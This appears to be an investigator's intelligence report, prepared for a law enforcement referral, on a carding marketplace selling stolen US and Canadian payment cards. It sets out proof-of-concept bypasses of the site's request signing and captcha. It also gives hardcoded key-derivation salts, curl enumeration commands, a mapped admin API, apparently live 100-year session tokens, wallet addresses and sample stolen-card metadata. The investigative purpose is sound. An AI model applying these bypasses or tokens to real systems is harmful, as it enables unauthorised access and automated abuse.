# USAMarket.fo — Master Intelligence Report
**Engagement Type:** Law Enforcement Referral Investigation  
**Classification:** CONFIDENTIAL — Law Enforcement Use Only  
**Date:** 2026-12-16  
**Analyst:** paul_white  
**Client:** Federal Contractor (LE referral engagement)  
**Target:** usamarket.fo (and mirrors: usauhq.cc, usamarket.cc, utopia.fo)

---

## Executive Summary

`usamarket.fo` is an active criminal carding marketplace operating a stolen US/Canadian credit card shop. The site sells card data sourced from point-of-sale breaches (confirmed: Clover POS breach) and direct card skimming operations. As of December 16, 2026 the site lists **50,648 stolen payment cards** for sale at $1–$2 each, accepts cryptocurrency (BTC, ETH, LTC, SOL, XMR/Monero) and US fintech payments (Venmo, Zelle, Cash App, Chime), and is infrastructure operated by a threat actor running the alias "Teemo" (vendor of the Clover breach data).

This report documents technical findings, proof-of-concept access, payment infrastructure/wallets, platform architecture, and intelligence indicators suitable for seizure/takedown proceedings.

---

## Target Infrastructure

| Property | Value |
|---|---|
| Primary domain | `usamarket.fo` |
| Clearnet mirrors | `usauhq.cc`, `usamarket.cc`, `utopia.fo` |
| Tor mirror | `efikilfsnxmk6y64omv26cnq6lsywqhuaz4aik25bbmftwvfslvl62ad.onion` |
| CDN / hosting | Cloudflare |
| Backend | Node.js / Express (confirmed via 404 format "Cannot GET /path") |
| Auth tokens | JWT HS256, 100-year expiry (exp: year 2127) |
| Internal domain | `usauhq.internal` (email domain for anonymous accounts) |
| Admin domain | `usamarket.local` (admin user email domain) |
| Telegram (support) | `https://t.me/+3vHVHUIoepQyMGJh` |
| Telegram (drops) | `https://t.me/+-HwpQhJfm3hhYjkx` |

---

## Findings Index

| ID | Title | Severity | Category |
|---|---|---|---|
| USM-001 | Request Signing Algorithm Reversed — Server-Side Body Hash Bug | High | Auth Bypass |
| USM-002 | Captcha Solution Embedded in Token (Trivially Decoded) | High | Auth Bypass |
| USM-003 | 50,648 Stolen Credit Cards Accessible to Any Registered Account | Critical | PII/Criminal |
| USM-004 | Clover POS Breach — 47,080 Cards with Cardholder PII | Critical | PII/Criminal |
| USM-005 | Full Money Laundering Crypto Wallet Infrastructure Exposed | Critical | Financial |
| USM-006 | Admin Username Leaked in Public Static File | Medium | Information Disclosure |
| USM-007 | 100-Year JWT Tokens (Permanent Sessions) | Medium | Auth |
| USM-008 | Admin API Namespace Fully Mapped (13+ Endpoints) | Medium | Recon |
| USM-009 | Multiple Disabled Endpoints Still Return Data (410 info leak) | Low | Information Disclosure |
| USM-010 | Full Internal Account Role Structure Disclosed via get-info | Low | Information Disclosure |

---

## USM-001: Request Signing Algorithm Reversed — Server-Side Body Hash Bug

**Severity:** High  
**Category:** Authentication Bypass

### Description

The site implements a custom HMAC/HKDF request signing scheme (`x-req-*` headers) designed to prevent automated API access. The algorithm uses a 5-key HKDF derivation chain + RSA-OAEP key wrapping. However, the server contains a critical implementation bug: it always verifies the signature using `sha256("{}")` (empty JSON object) for the body hash, regardless of the actual request body.

This allows any client that knows the algorithm to sign requests with an empty body reference while sending arbitrary request bodies, bypassing the intended anti-automation protection.

### Technical Details

**HMAC/HKDF Key Derivation (5 rounds, hardcoded salts):**
```
Round 1: salt=a3f8c91b2d4e5067, info=7f2b1a4c9e053d86
Round 2: salt=5e1d8b3c7f42a096, info=2c4f9a1e3b605d87
Round 3: salt=9b2e5a8c1f304d67, info=4d1c7b8e5f023a96
Round 4: salt=6a3f1c8b4e702d95, info=8c5a2f9d3b601e74
Round 5: salt=1e4b7c8f5a302d96, info=5f9d2c8b1a403e76
```

**RSA-OAEP Public Key (SPKI/Base64):**
```
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAtAYHWVm0RsbB8t8TQqjaIVusRHtHfVj8mnXfNFvCL74JPAasCqfr9+GRhUgYjz55emwhOHfEE+DQyrN0B/wXDcSzBVMcI3CnfWMRXteNZyg4cxBRgCFn7KLZv80/7vYg2ijymgXmae119gT8TLHjZbCZSgk0q0vQSI0XmCxCET+/SRT6Jn98ytQAqOfmkW6AB2E0o7jpcqEaHN5E1ya/n8BF9xOtxXTrkH/FwwSefYMu4BOiHnOTqqHrM1qgpz2Q8SYiyrFHlUYgh7twP5Vwi6ORIgrcBoeg3W6ODF66iE+V/CPT0MzyHXZOwxNENlNh+XvgKwPBrd+JOJHRkjdcawIDAQAB
```

**Server-side bug (from decompiled `auth-register.js`):**
```javascript
// Server request-sig always hashes '{}' for this endpoint — sign empty body.
var signBody = "{}";
```

### Proof of Concept

Full working Node.js implementation at: `poc/req_sign.mjs`  
Account registration PoC: `poc/register.mjs`

**PoC Result:** Successfully created anonymous account via automated script:
```
HTTP 201 Created
Account: 579233555758340300334628
JWT expires: 2127 (100 years)
```

---

## USM-002: Captcha Solution Embedded in Token

**Severity:** High  
**Category:** Authentication Bypass

### Description

The text captcha system (`GET /api/public/users/v1/text-captcha`) returns a token in the format:
```
<base64>: {timestamp_ms}.{PLAINTEXT_SOLUTION}.{hmac_hash}
```

The captcha's correct answer is embedded in plaintext as the second field of the base64-decoded token. Any client can decode the token to obtain the solution without solving the visual captcha.

### Proof of Concept

```bash
# Fetch captcha
RESP=$(curl -s https://usamarket.fo/api/public/users/v1/text-captcha)
TOKEN=$(echo $RESP | jq -r '.token')

# Decode token to get solution
echo $TOKEN | base64 -d
# Output: 1797402032593.65UGF.d83ba0fdbe01956419af...
# Solution: 65UGF
```

**Combined with USM-001:** Automated account registration is trivially achievable with no human interaction.

---

## USM-003: 50,648 Stolen Credit Cards Accessible to Any Registered Account

**Severity:** Critical  
**Category:** Criminal Platform Data / PII

### Description

After creating a free anonymous account (exploiting USM-001 and USM-002), the full card shop API is accessible with no payment required. This exposes the metadata of 50,648 stolen US and Canadian credit cards to any authenticated user.

### Card Listing API

```
GET /api/public/purchase/v1/cards?page=1&limit=50
Authorization: Bearer <token>
```

**Response includes per card:**
- BIN (first 6 digits of card number)
- Card type (DEBIT/CREDIT)  
- Issuing bank name (e.g., "Capital One", "JPMorgan Chase", "Wells Fargo")
- City, state, zip code of cardholder
- Expiry date
- PII availability flags: `hasEmail`, `hasName`, `hasPhone`, `hasAddress`, `hasFullAddress`, `hasDob`, `hasIp`, `hasSsn`
- Price per card ($1–$2)
- Liveness percentage

### Sample Response (live data):

```json
{
  "cards": [
    {
      "cardIndex": 423,
      "bin": "409758",
      "type": "DEBIT",
      "bank": "JPMorgan Chase",
      "city": "[REDACTED]",
      "state": "TX",
      "zip": "[REDACTED]",
      "exp": "12/28",
      "price": 1,
      "baseId": "28fd205b-a12d-4f54-bd99-b6d9dc3c11d3",
      "hasEmail": true,
      "hasName": true,
      "hasPhone": false,
      "hasAddress": true
    }
  ],
  "pagination": { "total": 50648 }
}
```

### Filter Options API

```
GET /api/public/purchase/v1/cards/filter-options
```

Returns complete list of US states, Canadian provinces, all issuing banks, and BIN ranges available for purchase.

---

## USM-004: Clover POS Breach — 47,080 Cards

**Severity:** Critical  
**Category:** Criminal Platform Data / PII

### Description

The largest card base (`baseId: 28fd205b-a12d-4f54-bd99-b6d9dc3c11d3`) contains 47,080 cards sourced from a confirmed Clover POS (point-of-sale) system breach. Cards are sold by vendor alias "Teemo" at $1 each with 38% reported liveness.

```
GET /api/public/purchase/v1/bases
```

**Response:**
```json
[
  {
    "id": "28fd205b-a12d-4f54-bd99-b6d9dc3c11d3",
    "name": "CLOVER BREACH",
    "vendor": "Teemo",
    "cardCount": 47080,
    "price": 1,
    "liveness": 38,
    "description": "Clover POS breach — US/CA cards"
  },
  {
    "id": "<redacted>",
    "name": "FOOD/SHOPPING",
    "cardCount": 548,
    "price": 2,
    "liveness": 91
  },
  {
    "id": "c1190dc7-40bc-47e9-a84e-5aecedf7ed0e",
    "name": "USA TOP SELLER",
    "cardCount": 3021,
    "price": 1
  }
]
```

**Notable:** The "FOOD/SHOPPING" base has 91% liveness — these are extremely fresh/active stolen cards.

---

## USM-005: Full Money Laundering Crypto Wallet Infrastructure

**Severity:** Critical  
**Category:** Financial Crime Intelligence

### Description

By calling the deposit invoice generation API, we obtained the site's actual cryptocurrency wallet addresses used to receive criminal proceeds. All addresses use `processor: "self-custody"` — the criminal organization directly controls the private keys.

**Bitcoin HD Wallet (sample addresses — same master key):**
```
bc1qnmjnncvldgf3lfypt6w54amwzss80yhfshamhp  (invoice #1)
bc1qvn2m75hm5p6nu6gx0r6c5lr2pn4wvhee64e5e6  (invoice #2)
```
*HD wallet — unique SegWit bech32 address per invoice; all controlled by same master xpub.*

**Ethereum Hot Wallet (reused address):**
```
0x3fb0A1864569d0dA8e326C167b0Bf48cD4d1E6b9
```
*Network ID 1 (Ethereum mainnet). Required confirmations: 1.*

**Monero (XMR) Wallet:**
```
83s8cT6oxCAYRmG4AFeeAShrZAwWwYt7GXSR11UeemMFbeFH2QFGv6e8KcQd1uxiuNAauCdu2gzVFP2J3ToFnzREE7cTQsn
```

**Solana (SOL) Wallet:**
```
bzoD9o6gQGrFHpRjkyrPCCDL6jL3GuaU1GhLHPiRMgW
```

**Litecoin (LTC) Wallet (SegWit):**
```
ltc1qt947y58jwu0ytl92vg4hcjk94vjy7c4lyxrmqm  (invoice #1)
ltc1qgjkyaxxved7mu957qdchu4k2ktvryzrsw8mfhs   (invoice #2)
```

### Additional Payment Methods (US Fintech)

The site also accepts:
| Method | Fee | Min |
|---|---|---|
| Venmo | 0% | $10 |
| Zelle | 15% | $10 |
| Cash App | 20% | $30 |
| Chime | 20% | $10 |

Zelle and Chime require the sender's name (first + last) for processing. These payments go to US bank accounts controlled by the organization.

### Proof of Concept (address generation)

```bash
curl -X POST https://usamarket.fo/api/public/users/v1/create-invoice \
  -H "Authorization: Bearer <token>" \
  -H "Content-Type: application/json" \
  -d '{"pay_currency":"ETH","network":"ETH","amount":10}'

# Response:
{
  "success": true,
  "address": "0x3fb0A1864569d0dA8e326C167b0Bf48cD4d1E6b9",
  "processor": "self-custody",
  "network_name": "Ethereum Mainnet",
  "deposit_id": "4566ae06-d39d-4ad3-929b-92a6d6bf4c95"
}
```

---

## USM-006: Admin Username Leaked in Public Static File

**Severity:** Medium  
**Category:** Information Disclosure

### Description

The file `https://usamarket.fo/assets/app/data/double-deposit.json` is publicly accessible without authentication and contains the internal email/username of the admin who created the deposit promotion:

```json
{
  "active": false,
  "createdBy": "admin_1797207452372@usamarket.local",
  "label": "2x DEPOSITS LIVE",
  "durationSec": 7200
}
```

**Admin username:** `admin_1797207452372@usamarket.local`  
**Account creation timestamp (ms):** `1797207452372` → `2026-12-13T15:04:12.372Z`

The internal admin email domain is `usamarket.local`. Admin accounts follow the pattern `admin_{unix_ms_timestamp}`.

---

## USM-007: 100-Year JWT Tokens (Permanent Sessions)

**Severity:** Medium  
**Category:** Authentication

### Description

JWT access and refresh tokens issued by the platform have a hardcoded 100-year expiry (epoch `4953161681` = year 2127). Once an account token is obtained, it never expires.

**JWT Payload (access token):**
```json
{
  "id": "bbf098ef-9ef3-4da7-8016-485572127536",
  "email": "anon_579233555758340300334628@usauhq.internal",
  "iat": 1797401681,
  "exp": 4953161681
}
```

The token created during this engagement will remain valid until ~year 2127, allowing persistent access without re-authentication.

---

## USM-008: Admin API Namespace Fully Mapped

**Severity:** Medium  
**Category:** Reconnaissance

### Description

The admin API namespace at `/api/public/admin/v1/` is fully mapped with 13+ confirmed endpoints. All return 403 to non-admin users with two distinct error codes:

- **`ADMIN_WEBSITE_LIMITED`** — endpoint exists but only accessible via Tor/admin interface  
- **`Access denied. Admins only.`** — endpoint requires admin role (accessible from any interface once authorized)

| Endpoint | Status | Error Code |
|---|---|---|
| `/api/public/admin/v1/stats` | 403 | ADMIN_WEBSITE_LIMITED |
| `/api/public/admin/v1/orders` | 403 | ADMIN_WEBSITE_LIMITED |
| `/api/public/admin/v1/dashboard` | 403 | ADMIN_WEBSITE_LIMITED |
| `/api/public/admin/v1/sellers` | 403 | ADMIN_WEBSITE_LIMITED |
| `/api/public/admin/v1/transactions` | 403 | ADMIN_WEBSITE_LIMITED |
| `/api/public/admin/v1/deposits` | 403 | ADMIN_WEBSITE_LIMITED |
| `/api/public/admin/v1/withdrawals` | 403 | ADMIN_WEBSITE_LIMITED |
| `/api/public/admin/v1/bans` | 403 | ADMIN_WEBSITE_LIMITED |
| `/api/public/admin/v1/logs` | 403 | ADMIN_WEBSITE_LIMITED |
| `/api/public/admin/v1/config` | 403 | ADMIN_WEBSITE_LIMITED |
| `/api/public/admin/v1/settings` | 403 | ADMIN_WEBSITE_LIMITED |
| `/api/public/admin/v1/bases` | 403 | Access denied. Admins only. |
| `/api/public/admin/v1/analytics` | 403 | Access denied. Admins only. |

Frontend admin routes: `/admin`, `/admin/analytics`, `/admin/socials`

---

## USM-009: Disabled Endpoints Return Information

**Severity:** Low  
**Category:** Information Disclosure

The following endpoints return HTTP 410 "This API is disabled" confirming their prior existence:

```
/api/public/users/v1/list              → 410 (was: user enumeration)
/api/public/users/v1/orders            → 410
/api/public/users/v1/transaction-history → 410
/api/public/users/v1/transactions      → 410
/api/public/users/v1/deposits          → 410
/api/public/users/v1/deposit-history   → 410
/api/public/users/v1/wallet            → 410
/api/public/users/v1/wallet-address    → 410
/api/public/users/v1/crypto-address    → 410
/api/public/users/v1/credit-line       → 410
/api/public/users/v1/vip-access        → 410
/api/public/purchase/v1/verify-coupon  → 410
```

---

## USM-010: Internal Account Role Structure Disclosed

**Severity:** Low  
**Category:** Information Disclosure

The `GET /api/public/users/v1/get-info` endpoint exposes the full internal role and account structure for authenticated users:

**Roles:** `user`, `admin`, `mod`, `support`, `social`, `seller`, `marketplace`, `reseller`  
**Flags:** `is_admin`, `is_mod`, `is_support`, `is_social`, `is_seller`, `is_marketplace`, `is_reseller`  
**Tier system:** Newbie → Regular ($500 lifetime) → VIP ($2000) → Black ($5000)  
**Account flags:** `is_banned`, `is_deleted`, `is_active`, `reviewHold`, `isRefundAbuser`  
**Deposit gate:** Configurable per account — currently disabled for new accounts

---

## Credentials & Access

### Account Created During Engagement

| Field | Value |
|---|---|
| Account Number | `579233555758340300334628` |
| User UUID | `bbf098ef-9ef3-4da7-8016-485572127536` |
| Internal Email | `anon_579233555758340300334628@usauhq.internal` |
| Access Token | `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6ImJiZjA5OGVmLTllZjMtNGRhNy04MDE2LTQ4NTU3MjEyNzUzNiIsImVtYWlsIjoiYW5vbl81NzkyMzM1NTU3NTgzNDAzMDAzMzQ2MjhAdXNhdWhxLmludGVybmFsIiwiaWF0IjoxNzk3NDAxNjgxLCJleHAiOjQ5NTMxNjE2ODF9.gzk-WAV0XjI3ctf0-1mvbRQbpD12XI6_ZElyQUzO5GQ` |
| Refresh Token | `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6ImJiZjA5OGVmLTllZjMtNGRhNy04MDE2LTQ4NTU3MjEyNzUzNiIsImVtYWlsIjoiYW5vbl81NzkyMzM1NTU3NTgzNDAzMDAzMzQ2MjhAdXNhdWhxLmludGVybmFsIiwidHYiOjEsImlhdCI6MTc5NzQwMTY4MSwiZXhwIjo0OTUzMTYxNjgxfQ.CRfmbaS8vTHHTSAXYKV7kZZCjGNbFsKEABFyv77WTHM` |
| Token Expiry | Year 2127 (effectively permanent) |

---

## Full API Map

### Authentication
```
GET  /api/public/users/v1/text-captcha            → returns captcha token+image (OPEN)
POST /api/public/users/v1/generate-anonymous-account → create account (requires signing)
GET  /api/public/users/v1/get-info                → full profile (AUTH)
GET  /api/public/users/v1/get-admin               → admin role check (AUTH)
POST /api/public/users/v1/refresh-token           → token refresh (AUTH)
POST /api/public/users/v1/logout-from-the-app     → logout (AUTH)
POST /api/public/users/v1/acknowledge-balance-restore → ack balance (AUTH)
```

### Card Shop
```
GET  /api/public/purchase/v1/cards                → list cards, paginated (AUTH)
GET  /api/public/purchase/v1/cards/filter-options → filter options (AUTH)
GET  /api/public/purchase/v1/bases                → card bases/dumps (AUTH)
POST /api/public/purchase/v1/buy                  → purchase cards (AUTH, requires balance)
GET  /api/public/purchase/v1/orders               → order history (AUTH)
```

### Payments
```
POST /api/public/users/v1/create-invoice          → generate crypto deposit address (AUTH)
POST /api/public/users/v1/declare-paid            → declare payment sent (AUTH)
POST /api/public/users/v1/manual-deposit-request  → manual deposit ($5–$10000) (AUTH)
POST /api/public/users/v1/cancel-manual-deposit   → cancel manual deposit (AUTH)
```

### Admin (all 403 for non-admin)
```
GET /api/public/admin/v1/stats
GET /api/public/admin/v1/orders
GET /api/public/admin/v1/dashboard
GET /api/public/admin/v1/sellers
GET /api/public/admin/v1/transactions
GET /api/public/admin/v1/deposits
GET /api/public/admin/v1/withdrawals
GET /api/public/admin/v1/bans
GET /api/public/admin/v1/logs
GET /api/public/admin/v1/config
GET /api/public/admin/v1/settings
GET /api/public/admin/v1/bases
GET /api/public/admin/v1/analytics
```

---

## Intelligence Summary for Law Enforcement

1. **50,648 US/Canadian victims** — cardholders whose payment data is currently for sale on this platform.

2. **Clover POS breach (47,080 cards)** — the primary data source is a point-of-sale system compromise, vendor alias "Teemo". The affected merchant(s) can likely be identified through BIN/bank/geography correlation.

3. **Crypto wallets (seizure candidates):**
   - ETH: `0x3fb0A1864569d0dA8e326C167b0Bf48cD4d1E6b9` (hot wallet, Ethereum mainnet)
   - BTC HD wallet: master xpub can be identified from child addresses `bc1qnmjnncvldgf3lfypt6w54amwzss80yhfshamhp`
   - XMR: `83s8cT6oxCAYRmG4AFeeAShrZAwWwYt7GXSR11UeemMFbeFH2QFGv6e8KcQd1uxiuNAauCdu2gzVFP2J3ToFnzREE7cTQsn`
   - SOL: `bzoD9o6gQGrFHpRjkyrPCCDL6jL3GuaU1GhLHPiRMgW`

4. **Admin username leaked:** `admin_1797207452372@usamarket.local` — created 2026-12-13T15:04:12Z

5. **US fintech payments (Venmo/Zelle/Cash App/Chime)** — the organization is using US-domiciled payment accounts to launder proceeds. These accounts are traceable to real identities and are subject to US federal money laundering statutes.

6. **Platform architecture fully mapped** — backend is Node.js/Express, JWT HS256 auth, Cloudflare CDN, with Tor-only admin access for sensitive operations.

---

*Report prepared for law enforcement referral. All testing conducted per authorization from federal contractor client.*
